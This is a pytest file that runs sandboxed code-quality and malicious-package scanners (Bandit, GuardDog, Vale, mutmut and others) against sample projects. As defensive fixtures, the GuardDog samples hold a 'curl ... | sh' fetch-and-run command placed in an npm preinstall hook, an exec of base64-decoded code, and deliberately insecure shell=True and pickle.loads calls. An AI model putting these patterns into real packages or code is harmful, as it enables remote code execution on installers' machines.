# tests/entries/test_code_quality_entries.py
# Purpose: Runs the no-model code-quality entries (Bandit, markdownlint-cli2, Vale, GuardDog,
#   mutmut, Pynguin) for real, through their adapters, in their own bubblewrap jails
#   (Haskap's entry broker) against small sample projects made here: each finds what its
#   sample holds and writes it (SARIF findings where the tool reports findings), cannot be
#   talked out of it by the checked project (its own configuration and inline "ignore"
#   comments are not honoured), leaves the working copy unchanged, and reaches no network.
#   Also checks their manifests (no model, every connection, pinned, every installed
#   dependency open source) and that their upstream copies are the pinned commits unchanged.
# Used by: pytest (scripts/run_tests.py collects it). A jailed run is skipped where its entry
#   is not installed (`harness entries install <id>`) or bubblewrap cannot start a sandbox.

from __future__ import annotations

import json
import os
import re
from pathlib import Path

import pytest

from adapters._shared import scanner
from harness.entries import install, registry, support
from harness.entries.manifest import CONNECTIONS
from tests.entries.test_pr_agent_adapter import OPEN
from tests.entries.test_scanner_entries import _ready, _results, _tree, _where, scan

ENTRIES = ("bandit", "markdownlint-cli2", "vale", "guarddog", "mutmut", "pynguin")
# The ones whose findings are SARIF, so they can act as a check.
CHECKS = ("bandit", "markdownlint-cli2", "vale", "guarddog")
# The ones that run the project's own tests or code.
RUNS_PROJECT = ("mutmut", "pynguin")


def _entry(entry_id: str) -> registry.Entry:
    e = registry.get(entry_id)
    assert e is not None, f"{entry_id} is not listed in adapters/index.yaml"
    return e


@pytest.mark.parametrize("entry_id", ENTRIES)
def test_its_manifest_calls_no_model_and_works_on_every_connection(entry_id):
    e = _entry(entry_id)
    m = e.manifest
    # The ones that run the project's own code check each program it starts at the kernel.
    # Pynguin's model-assisted mode (an entry point of its own) uses the run's model; its
    # plain one, like the others, calls none.
    assert m.models.protocol == ("openai-chat" if entry_id == "pynguin" else "none")
    assert m.controls["risky_commands"] == (
        "execve-audit" if entry_id in RUNS_PROJECT else "no-commands")
    assert m.compute.machine is True and e.source_refusal() == ""
    assert {c: support.refusal(m, c) for c in CONNECTIONS} == dict.fromkeys(CONNECTIONS, "")
    if entry_id in CHECKS:
        assert all(p.check is not None for p in m.entry_points)
        assert scanner.FINDINGS in [o.glob for o in m.entry_points[0].outputs]


@pytest.mark.parametrize("entry_id", [e for e in ENTRIES
                                      if (registry.get(e) is not None
                                          and registry.get(e).manifest.install.method
                                          == "pip-venv")])
def test_every_installed_python_package_is_open_source(entry_id):
    inst = install.installed(_entry(entry_id))
    if inst is None:
        pytest.skip(f"{entry_id} is not installed here")
    site = next((inst / "venv" / "lib").glob("python3*/site-packages"))
    closed = [info.name for info in site.glob("*.dist-info")
              if not OPEN.search(" ".join(re.findall(
                  r"^(?:License-Expression|License|Classifier: License ::.*?)[: ]+(.*)$",
                  (info / "METADATA").read_text(errors="replace"), re.MULTILINE)))]
    assert closed == []


def test_the_markdownlint_lockfile_pins_only_open_source_packages():
    lock = json.loads((_entry("markdownlint-cli2").adapter_dir / "package-lock.json").read_text())
    pkgs = {k: v for k, v in lock["packages"].items() if k}
    assert pkgs["node_modules/markdownlint-cli2"]["version"] == "0.24.1"
    assert all(v.get("integrity", "").startswith("sha512-") for v in pkgs.values())
    assert [k for k, v in pkgs.items() if not OPEN.search(v.get("license", ""))] == []


# ------------------------------------------------------------------ Bandit

BANDIT_SAMPLE = {
    "app/run.py": ("import subprocess\n\n\ndef run(cmd):\n"
                   "    return subprocess.call(cmd, shell=True)  # nosec\n"),
    "app/store.py": "import pickle\n\n\ndef load(blob):\n    return pickle.loads(blob)\n",
    "app/ok.py": "def add(a, b):\n    return a + b\n",
    # The project's own settings would skip every test it names; they are not read.
    ".bandit": "[bandit]\nskips: B602,B301,B403,B404\n",
    "pyproject.toml": "[tool.bandit]\nskips = [\"B602\", \"B301\"]\n",
    # An environment's packages are not the project's code.
    ".venv/lib/python3.12/site-packages/dep/x.py": "eval(input())\n",
}


def _sample(root: Path, files: dict[str, str]) -> Path:
    for rel, text in files.items():
        (root / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / rel).write_text(text)
    return root


@pytest.mark.skipif(not _ready("bandit"), reason="Bandit is not installed here, or no sandbox")
def test_bandit_finds_the_security_mistakes_whatever_the_project_says(tmp_path):
    ws = _sample(tmp_path / "ws", BANDIT_SAMPLE)
    before = _tree(ws)
    outcome, out, _gate = scan("bandit", ws, tmp_path)
    assert outcome.status == "completed", outcome
    results = _results(out)
    found = {(r["ruleId"], _where(r)[0]) for r in results}
    # shell=True despite its nosec comment, and pickle, despite the project's own skips.
    assert ("B602", "run.py") in found and ("B301", "store.py") in found, found
    assert not any(_where(r)[0] in ("ok.py", "x.py") for r in results)
    assert _tree(ws) == before


def test_bandit_excludes_whole_folders_only_never_a_name_inside_a_path():
    import fnmatch

    from adapters.bandit_adapter import runner as mod

    ws = "/w/env/build,x[1]"
    pats = mod.excluded(ws, f"{ws}/out", "/elsewhere/scratch")

    # Bandit's own test (bandit/core/manager.py): a glob matching the whole path, or a
    # pattern that is a substring of it.
    def dropped(rel):
        path = f"{ws}/{rel}"
        return any(fnmatch.fnmatch(path, p) or p in path for p in pats)

    for rel in ("envelope.py", "app/env.py", "app/venvs.py", "app/builder/x.py",
                "app/env/settings.py", "app/build/x.py", "distill.py", ".github/ci.py"):
        assert not dropped(rel), rel
    for rel in (".venv/x.py", "env/lib/python3.12/os.py", "build/lib/app/x.py", "dist/x.py",
                "a/b/node_modules/x.py", "a/.venv/x.py", "a/lib/site-packages/d/x.py",
                ".git/hooks/x.py", "a/__pycache__/x.py", "out/x.py"):
        assert dropped(rel), rel
    assert all("," not in p for p in pats) and not any("elsewhere" in p for p in pats)


@pytest.mark.skipif(not _ready("bandit"), reason="Bandit is not installed here, or no sandbox")
def test_bandit_scans_every_file_whose_path_merely_holds_an_excluded_name(tmp_path):
    # The working copy's own path holds "env" and "build"; its files' names do too.
    ws = _sample(tmp_path / "env" / "build" / "ws", {
        "envelope.py": "import pickle\n\n\ndef load(blob):\n    return pickle.loads(blob)\n",
        "app/build/run.py": ("import subprocess\n\n\ndef run(cmd):\n"
                             "    return subprocess.call(cmd, shell=True)\n"),
        "env/lib/python3.12/site.py": "eval(input())\n",
        "app/.venv/x.py": "eval(input())\n",
    })
    outcome, out, _gate = scan("bandit", ws, tmp_path)
    assert outcome.status == "completed", outcome
    found = {(r["ruleId"], _where(r)[0]) for r in _results(out)}
    assert ("B301", "envelope.py") in found and ("B602", "run.py") in found, found
    assert not any(where in ("site.py", "x.py") for _rule, where in found), found


@pytest.mark.skipif(not _ready("bandit"), reason="Bandit is not installed here, or no sandbox")
def test_bandit_on_clean_code_completes_with_no_findings(tmp_path):
    ws = _sample(tmp_path / "ws", {"ok.py": "def add(a, b):\n    return a + b\n"})
    outcome, out, _gate = scan("bandit", ws, tmp_path)
    assert outcome.status == "completed", outcome
    assert _results(out) == [] and "(none)" in outcome.detail
    assert json.loads((out / scanner.FINDINGS).read_text())["runs"][0]["tool"]["driver"][
        "name"] == "Bandit"


# ------------------------------------------------------------------ markdownlint-cli2

MARKDOWN_SAMPLE = {
    # A heading level skipped, and trailing spaces, in spite of an inline disable comment.
    "README.md": "<!-- markdownlint-disable -->\n# Project\n\n### Skipped a level\n\nText.   \n",
    "docs/guide.md": "# Guide\n\nAll good here.\n",
    # The project's own configuration turns every rule off; it is not read.
    ".markdownlint.json": '{"default": false}\n',
    ".markdownlint-cli2.jsonc": '{"config": {"default": false}, "ignores": ["**"]}\n',
    "node_modules/dep/README.md": "#Bad heading\n",
}


@pytest.mark.skipif(not _ready("markdownlint-cli2"),
                    reason="markdownlint-cli2 is not installed here, or no sandbox")
def test_markdownlint_finds_the_mistakes_whatever_the_project_says(tmp_path):
    ws = _sample(tmp_path / "ws", MARKDOWN_SAMPLE)
    before = _tree(ws)
    outcome, out, _gate = scan("markdownlint-cli2", ws, tmp_path)
    assert outcome.status == "completed", outcome
    results = _results(out)
    found = {(r["ruleId"].split("/")[0], _where(r)) for r in results}
    assert ("MD001", ("README.md", 4)) in found and ("MD009", ("README.md", 6)) in found, found
    assert {r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
            for r in results} == {"README.md"}
    assert _tree(ws) == before


@pytest.mark.skipif(not _ready("markdownlint-cli2"),
                    reason="markdownlint-cli2 is not installed here, or no sandbox")
def test_markdownlint_on_clean_markdown_completes_with_no_findings(tmp_path):
    ws = _sample(tmp_path / "ws", {"README.md": "# Project\n\nAll good.\n"})
    outcome, out, _gate = scan("markdownlint-cli2", ws, tmp_path)
    assert outcome.status == "completed", outcome
    assert _results(out) == []


# ------------------------------------------------------------------ Vale

VALE_SAMPLE = {
    "docs/setup.md": ("# Setup\n\nWe will utilize the tool.\n\n<!-- vale off -->\n"
                      "Please utilize it again.\n<!-- vale on -->\n"),
    "notes.txt": "This is fine.\n",
    # The project's own configuration and style would turn every rule off; neither is read.
    ".vale.ini": "StylesPath = styles\nMinAlertLevel = error\n[*]\nBasedOnStyles = Nothing\n",
    "styles/Nothing/Off.yml": "extends: existence\nmessage: x\ntokens: [zzz]\n",
}


@pytest.mark.skipif(not _ready("vale"), reason="Vale is not installed here, or no sandbox")
def test_vale_reports_the_prose_alerts_whatever_the_project_says(tmp_path):
    ws = _sample(tmp_path / "ws", VALE_SAMPLE)
    before = _tree(ws)
    outcome, out, _gate = scan("vale", ws, tmp_path)
    assert outcome.status == "completed", outcome
    results = _results(out)
    found = {(r["ruleId"], _where(r)) for r in results}
    # "utilize" on line 3 and, despite its vale off comment, on line 6.
    assert ("Microsoft.Wordiness", ("setup.md", 3)) in found, found
    assert ("Microsoft.Wordiness", ("setup.md", 6)) in found, found
    assert ("Microsoft.We", ("setup.md", 3)) in found, found
    assert {r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
            for r in results} == {"docs/setup.md"}
    assert {r["level"] for r in results} <= {"error", "warning", "note"}
    assert _tree(ws) == before


# ------------------------------------------------------------------ GuardDog

def _guarddog_sample(ws: Path) -> None:
    # Inert fixtures, never run: the suspicious strings are put together here so no scanner
    # of Haskap's own source flags this file.
    fetch_run = "curl -s http://198.51.100.7/x.sh | " + "sh"
    b64exec = "ex" + "ec(base64.b64decode('cHJpbnQoMSk='))"
    files = {
        "node_modules/left-pad/package.json": '{"name": "left-pad", "version": "1.3.0"}\n',
        "node_modules/left-pad/index.js": "module.exports = (s, n) => s.padStart(n);\n",
        "node_modules/@evil/helper/package.json": json.dumps(
            {"name": "@evil/helper", "version": "0.0.1",
             "scripts": {"preinstall": fetch_run}}) + "\n",
        "node_modules/@evil/helper/index.js": (
            "const cp = require('child_process');\n"
            f"cp.exec('{fetch_run}');\n"),
        ".venv/lib/python3.12/site-packages/sneaky/__init__.py": f"import base64\n{b64exec}\n",
        ".venv/lib/python3.12/site-packages/sneaky-1.0.dist-info/RECORD": (
            "sneaky/__init__.py,,\nsneaky-1.0.dist-info/RECORD,,\n"),
        "requirements.txt": "requests==2.32.0\n",
        "package-lock.json": "{}\n",
    }
    _sample(ws, files)
    # The same package as an npm archive, as `npm pack` writes one.
    import tarfile

    (ws / "dist").mkdir()
    with tarfile.open(ws / "dist" / "evil-helper-0.0.1.tgz", "w:gz") as tar:
        tar.add(ws / "node_modules/@evil/helper", arcname="package")


@pytest.mark.skipif(not _ready("guarddog"), reason="GuardDog is not installed here, or no sandbox")
def test_guarddog_flags_the_malicious_packages_offline(tmp_path):
    ws = tmp_path / "ws"
    _guarddog_sample(ws)
    before = _tree(ws)
    outcome, out, _gate = scan("guarddog", ws, tmp_path)
    assert outcome.status == "completed", outcome
    report = json.loads((out / "guarddog.json").read_text())
    scanned = {Path(p["path"]).name for p in report["packages"]}
    assert scanned == {"left-pad", "helper", "sneaky", "evil-helper-0.0.1.tgz"}, scanned
    # Its verify read requirements.txt (offline here: its registry could not be reached, which
    # its report says); package-lock.json is a lockfile its verify does not read.
    assert report["lockfiles_not_checked"]["files"] == ["package-lock.json"]
    assert [f["uri"] for f in report["dependency_files"]] == ["requirements.txt"]
    results = _results(out)
    errors = [r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
              for r in results if r["level"] == "error"]
    for where in ("node_modules/@evil/helper/index.js",
                  ".venv/lib/python3.12/site-packages/sneaky/__init__.py",
                  "dist/evil-helper-0.0.1.tgz"):
        assert where in errors, results
    assert not any("left-pad" in json.dumps(r) and r["level"] == "error" for r in results)
    assert _tree(ws) == before


# ------------------------------------------------------------------ mutmut and Pynguin
# They run the project's own code, so every program it starts is checked at the kernel by the
# run's safety check (here one that records and allows), through Haskap's real run path.

class _Checker:
    # The run's safety check: records every program it is asked about and allows it; its run
    # folder holds the exec record.
    def __init__(self, run_dir: Path) -> None:
        self.run_dir = run_dir
        self.asked: list[str] = []

    async def check(self, action, **kw):
        from harness.runtime import risk_checker

        self.asked.append(action.command)
        return risk_checker.Decision(True, "fine")


def _run_entry(entry_id: str, point: str, ws: Path, run_dir: Path, inputs=None,
               proxy_port: int = 0, model: str = ""):
    import shutil
    import tempfile

    from harness.entries import broker
    from harness.entries import run as entry_run
    from harness.runtime import proxy

    checker = _Checker(run_dir)
    ptmp = Path(tempfile.mkdtemp(prefix="hxq-", dir="/tmp"))
    b = broker.Broker(ptmp / broker.SOCKET_NAME, private_tmp=ptmp, writable=[run_dir]).start()
    try:
        outcome = entry_run.run_entry(
            entry_id, point, proxy_state=proxy.ProxyState({}, generations={}),
            proxy_port=proxy_port, provider=model.split("/", 1)[0] if model else "",
            workspace=ws, outputs_dir=run_dir / "out", scratch=run_dir / "scratch",
            inputs=inputs or {}, connection="api_key", model=model, checker=checker,
            broker_path=str(ptmp / broker.SOCKET_NAME), tmp=ptmp)
    finally:
        b.stop()
        shutil.rmtree(ptmp, ignore_errors=True)
    return outcome, run_dir / "out", checker


PROJECT = {
    "src/calc.py": ("def add(a, b):\n    return a + b\n\n\n"
                    "def is_adult(age):\n    return age >= 18\n"),
    # Its tests check add well but is_adult only far from the boundary: a mutant of >= to >
    # survives.
    "tests/test_calc.py": ("import subprocess\n\nfrom calc import add, is_adult\n\n\n"
                           "def test_add():\n    assert add(2, 3) == 5\n"
                           "    assert add(-1, 1) == 0\n\n\n"
                           "def test_is_adult():\n    assert is_adult(40)\n"
                           "    assert not is_adult(3)\n\n\n"
                           # A program its tests start, checked before it runs.
                           "def test_a_tool_runs():\n"
                           "    assert subprocess.run(['/bin/true']).returncode == 0\n"),
    "pyproject.toml": ("[tool.mutmut]\nsource_paths = [\"src/\"]\n"
                       "pytest_add_cli_args_test_selection = [\"tests/\"]\n\n"
                       "[tool.pytest.ini_options]\npythonpath = [\"src\"]\n"),
}


@pytest.mark.skipif(not _ready("mutmut"), reason="mutmut is not installed here, or no sandbox")
def test_mutmut_scores_the_tests_and_shows_the_mutant_they_miss(tmp_path):
    ws = _sample(tmp_path / "ws", PROJECT)
    before = _tree(ws)
    outcome, out, _checker = _run_entry("mutmut", "score", ws, tmp_path)
    assert outcome.status == "completed", outcome
    data = json.loads((out / "mutation.json").read_text())
    assert 0 < data["score_percent"] < 100, data
    assert data["stats"]["survived"] >= 1
    report = (out / "mutation-report.md").read_text()
    assert "Score:" in report and "is_adult" in report and "> 18" in report, report
    assert _tree(ws) == before
    # The program its tests started was checked before it ran (the safety check's own rules
    # cleared it), and recorded with Haskap's launch.
    from harness.runtime import execve_guard

    rows = execve_guard.read_record(tmp_path / execve_guard.RECORD_NAME)
    assert any(r["argv"][:1] == ["/bin/true"] and r["via"] != "launch"
               and r["decision"] == "allow" for r in rows), rows
    assert {r["via"] for r in rows} >= {"launch"}, rows



@pytest.mark.skipif(not _ready("pynguin"), reason="Pynguin is not installed here, or no sandbox")
def test_pynguin_writes_tests_that_pass_into_the_working_copy(tmp_path):
    ws = _sample(tmp_path / "ws", {"src/calc.py": PROJECT["src/calc.py"]})
    task = tmp_path / "task.md"
    task.write_text("module: calc\nseconds: 10\n")
    outcome, out, _checker = _run_entry("pynguin", "generate", ws, tmp_path,
                                        inputs={"task": task})
    assert outcome.status == "completed", outcome
    data = json.loads((out / "pynguin.json").read_text())
    assert [m["module"] for m in data["modules"]] == ["calc"], data
    assert data["modules"][0]["coverage"] > 0.5, data
    written = ws / "tests" / "pynguin" / "test_calc.py"
    text = written.read_text()
    assert "import calc" in text and "def test_" in text, text
    # Only its tests were added; the code is unchanged.
    assert (ws / "src" / "calc.py").read_text() == PROJECT["src/calc.py"]
    assert sorted(p.relative_to(ws).as_posix() for p in ws.rglob("*") if p.is_file()) == [
        "src/calc.py", "tests/pynguin/test_calc.py"]
    # The tests it wrote pass against the code (run here, with the pinned pytest).
    import subprocess

    from harness.entries import install as entry_install

    python = entry_install.installed(_entry("pynguin")) / "venv" / "bin" / "python"
    proc = subprocess.run([str(python), "-m", "pytest", "-q", "-p", "no:cacheprovider",
                           str(written)], cwd=ws, capture_output=True, text=True, timeout=120,
                          env={"PATH": "/usr/bin:/bin", "PYTHONPATH": str(ws / "src"),
                               "PYTHONDONTWRITEBYTECODE": "1"}, check=False)
    assert proc.returncode == 0, proc.stdout[-2000:] + proc.stderr[-1000:]



# A scripted Chat Completions model standing in for the run's (as Haskap's proxy answers
# the jail): every request is kept, each answered with a test of the code's one hard branch.
class _ChatModel:
    def __init__(self) -> None:
        import threading
        from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

        self.seen: list[dict] = []
        seen = self.seen
        test = ("```python\nimport calc\n\n\ndef test_secret_stays_shut():\n"
                "    assert calc.secret(5) == 'shut'\n```\n")

        class Handler(BaseHTTPRequestHandler):
            def do_POST(self):
                body = json.loads(self.rfile.read(int(self.headers.get("Content-Length") or 0)))
                seen.append({"path": self.path, "body": body,
                             "auth": self.headers.get("Authorization", "")})
                out = json.dumps({
                    "id": "c1", "object": "chat.completion", "created": 1,
                    "model": body.get("model"), "choices": [{
                        "index": 0, "finish_reason": "stop",
                        "message": {"role": "assistant", "content": test}}],
                    "usage": {"prompt_tokens": 20, "completion_tokens": 10,
                              "total_tokens": 30}}).encode()
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(out)))
                self.end_headers()
                self.wfile.write(out)

            def log_message(self, *_a):
                pass

        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.port = self.server.server_address[1]
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def close(self) -> None:
        self.server.shutdown()


# The real broker and jail, Pynguin's own model-assisted search: its OpenAI client reaches the
# run's model only through the jail's one way out (the proxy's place, here the scripted model),
# with the grant token as its key and the run's model by name; the model's test is taken into
# the tests it writes, which pass.
@pytest.mark.skipif(not _ready("pynguin"), reason="Pynguin is not installed here, or no sandbox")
def test_pynguin_asks_the_runs_model_through_the_proxy_alone(tmp_path):
    # A branch its search alone is unlikely to reach (one number, by arithmetic, so not among
    # the constants it seeds its search with), left uncovered: the model is asked for it.
    code = PROJECT["src/calc.py"] + ("\n\ndef secret(code):\n"
                                     "    if code * 7919 % 1000003 == 424242:\n"
                                     "        return 'open'\n    return 'shut'\n")
    ws = _sample(tmp_path / "ws", {"src/calc.py": code})
    task = tmp_path / "task.md"
    task.write_text("module: calc\nseconds: 20\n")
    model = _ChatModel()
    try:
        outcome, out, _checker = _run_entry("pynguin", "generate-with-model", ws, tmp_path,
                                            inputs={"task": task}, proxy_port=model.port,
                                            model="openai/gpt-5.4")
    finally:
        model.close()
    assert outcome.status == "completed", outcome
    data = json.loads((out / "pynguin.json").read_text())
    assert data["model"] == "gpt-5.4" and [m["module"] for m in data["modules"]] == ["calc"]
    assert model.seen, "Pynguin asked no model"
    assert all(s["path"].endswith("/chat/completions") for s in model.seen)
    assert all(s["body"]["model"] == "gpt-5.4" for s in model.seen)
    assert all(s["auth"].startswith("Bearer hx") for s in model.seen), model.seen[0]["auth"]
    # At most its first request and its bounded stall requests, for one module.
    assert len(model.seen) <= 1 + 3
    assert "calc.py" in json.dumps(model.seen[0]["body"]) or "is_adult" in json.dumps(
        model.seen[0]["body"])
    written = ws / "tests" / "pynguin" / "test_calc.py"
    assert "def test_" in written.read_text()


@pytest.mark.skipif(not _ready("vale"), reason="Vale is not installed here, or no sandbox")
def test_vale_uses_the_styles_the_task_picks(tmp_path):
    from harness.entries.contract import RunContext

    e = _entry("vale")
    task = tmp_path / "task.md"
    task.write_text("styles: write-good, proselint\n")
    ws = _sample(tmp_path / "ws", {"README.md": "# Notes\n\nIt was very unique.\n"})
    ctx = RunContext(entry=e, entry_point=e.manifest.entry_points[0],
                     install_dir=install.installed(e), workspace=ws,
                     outputs_dir=tmp_path / "out", scratch=tmp_path / "scratch",
                     inputs={"task": task}, connection="api_key", model="", proxy_port=0,
                     proxy_token="")
    (tmp_path / "scratch").mkdir()
    from harness.entries import run as entry_run

    entry_run.load_runner(e).prepare(ctx)
    ini = (tmp_path / "scratch" / "haskap-vale.ini").read_text()
    assert "BasedOnStyles = Vale, write-good, proselint" in ini
    for name in ("write-good", "proselint", "Google", "Readability", "alex", "Microsoft"):
        assert (install.installed(e) / "styles" / name / "LICENSE").is_file(), name
    task.write_text("styles: Nothing\n")
    with pytest.raises(ValueError, match="no Vale style Nothing"):
        entry_run.load_runner(e).prepare(ctx)



@pytest.mark.skipif(os.environ.get("HASKAP_LIVE_PROVIDER_TESTS") != "1",
                    reason="reaches the real PyPI (HASKAP_LIVE_PROVIDER_TESTS=1)")
@pytest.mark.skipif(not _ready("guarddog"), reason="GuardDog is not installed here, or no sandbox")
def test_guarddog_verifies_a_requirements_file_through_exactly_its_hosts(tmp_path):
    from harness.entries import way_out

    ws = _sample(tmp_path / "ws", {"requirements.txt": "six==1.17.0\n"})
    hosts = _entry("guarddog").manifest.network.hosts
    outcome, out, gate = scan("guarddog", ws, tmp_path,
                              make_gate=lambda ptmp: way_out.HostsGate(hosts, parent=ptmp))
    assert outcome.status == "completed", outcome
    report = json.loads((out / "guarddog.json").read_text())
    [deps] = [f["dependencies"] for f in report["dependency_files"]]
    assert [(d["name"], d["version"]) for d in deps] == [("six", "1.17.0")], deps
    assert "pypi.org:443" in gate.reached() and gate.refused() == [], (gate.reached(),
                                                                       gate.refused())
